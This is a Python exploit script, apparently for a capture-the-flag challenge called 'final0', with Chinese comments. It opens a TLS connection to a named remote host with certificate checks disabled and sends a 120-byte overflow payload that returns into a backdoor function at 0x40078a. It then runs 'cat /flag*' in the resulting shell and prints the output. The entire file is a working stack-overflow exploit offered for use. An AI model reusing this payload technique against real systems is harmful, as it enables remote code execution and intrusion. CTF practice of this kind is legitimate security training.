#!/usr/bin/env python3
# final0 远程打靶 —— 宿主机直连（标准库），ret2text 到后门
import socket, ssl, time, struct

host = "l7psauutlj3la2heshbdyn6fmi.env.ctf2.wetolink.com"
ip = "117.21.200.176"
port = 9997
OFFSET = 120
BACKDOOR = 0x40078a  # sub_400789 entry+1 (skip push rbp)

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
s = ctx.wrap_socket(socket.create_connection((ip, port), timeout=15), server_hostname=host)
s.settimeout(5)

def recvuntil(marker, timeout=8):
    data = b""
    s.settimeout(timeout)
    while not data.endswith(marker):
        try:
            d = s.recv(1)
        except Exception:
            break
        if not d:
            break
        data += d
    return data

recvuntil(b"give ur message:")
payload = b"A" * OFFSET + struct.pack("<Q", BACKDOOR)
s.sendall(payload + b"\n")            # gets 读 payload，strcpy 溢出 ret 到后门
time.sleep(0.5)                        # 等后门进入 /bin/sh
s.sendall(b"cat /flag* 2>&1; echo DONE\n")
time.sleep(1)
out = b""
s.settimeout(2)
try:
    while True:
        d = s.recv(4096)
        if not d:
            break
        out += d
except Exception:
    pass
import sys
sys.stdout.buffer.write(b"=== OUTPUT ===\n" + out + b"\n")
s.close()
